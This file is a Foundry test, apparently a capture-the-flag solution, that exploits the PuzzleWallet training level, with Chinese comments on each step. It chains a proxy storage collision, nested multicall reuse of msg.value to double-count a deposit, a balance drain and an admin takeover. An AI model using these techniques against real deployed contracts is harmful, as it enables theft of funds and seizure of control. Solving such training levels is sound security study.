// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {PuzzleWalletFactory} from "../src/levels/PuzzleWalletFactory.sol";
import {PuzzleWallet, PuzzleProxy} from "../src/levels/PuzzleWallet.sol";

// Level 24: PuzzleWallet —— 复合考点（代理存储冲突 + multicall msg.value 复用）
// 布局：proxy slot0 = pendingAdmin = wallet.owner；slot1 = admin = wallet.maxBalance
// ① proposeNewAdmin(player) 写 slot0 → 夺 owner
// ② owner 白名单自己
// ③ multicall 只防第一层 deposit，内层套 multicall 绕过 → balances 记账翻倍
// ④ execute 提光余额（满足 setMaxBalance 的 balance==0 前置）
// ⑤ setMaxBalance(player) 写 slot1 → proxy.admin = player
contract Level24_PuzzleWallet_Test is Test {
    address public player = makeAddr("player");
    PuzzleWalletFactory public factory;
    PuzzleProxy public proxy;
    PuzzleWallet public wallet;

    function setUp() public {
        factory = new PuzzleWalletFactory();
        address payable addr = payable(factory.createInstance{value: 0.001 ether}(player));
        proxy = PuzzleProxy(addr);
        wallet = PuzzleWallet(addr);
        vm.deal(player, 0.001 ether);
        assertEq(proxy.admin(), address(factory), "factory should start as admin");
    }

    function test_Solve() public {
        // ① 存储冲突夺 owner：proxy 的 pendingAdmin(slot0) = wallet 的 owner(slot0)
        vm.prank(player);
        proxy.proposeNewAdmin(player);
        assertEq(wallet.owner(), player, "owner not taken via storage collision");

        // ② 白名单自己
        vm.prank(player);
        wallet.addToWhitelist(player);
        assertTrue(wallet.whitelisted(player), "not whitelisted");

        // ③ msg.value 复用：外层 selector 是 multicall（不触发 deposit 检查），
        //    内层各自独立执行 deposit → 0.001 ether 记账两次
        bytes[] memory inner = new bytes[](1);
        inner[0] = abi.encodeWithSelector(PuzzleWallet.deposit.selector);
        bytes[] memory outer = new bytes[](2);
        outer[0] = abi.encodeWithSelector(PuzzleWallet.multicall.selector, inner);
        outer[1] = abi.encodeWithSelector(PuzzleWallet.multicall.selector, inner);

        vm.prank(player);
        wallet.multicall{value: 0.001 ether}(outer);
        assertEq(wallet.balances(player), 0.002 ether, "msg.value not double-counted");

        // ④ 提出全部余额（合约余额清零，解锁 setMaxBalance）
        vm.prank(player);
        wallet.execute(player, 0.002 ether, "");
        assertEq(address(proxy).balance, 0, "balance not drained");

        // ⑤ setMaxBalance 写 slot1 = proxy.admin
        vm.prank(player);
        wallet.setMaxBalance(uint256(uint160(player)));

        assertEq(proxy.admin(), player, "admin not taken");
        assertTrue(
            factory.validateInstance(payable(address(proxy)), player),
            "level 24 not cleared"
        );
    }
}
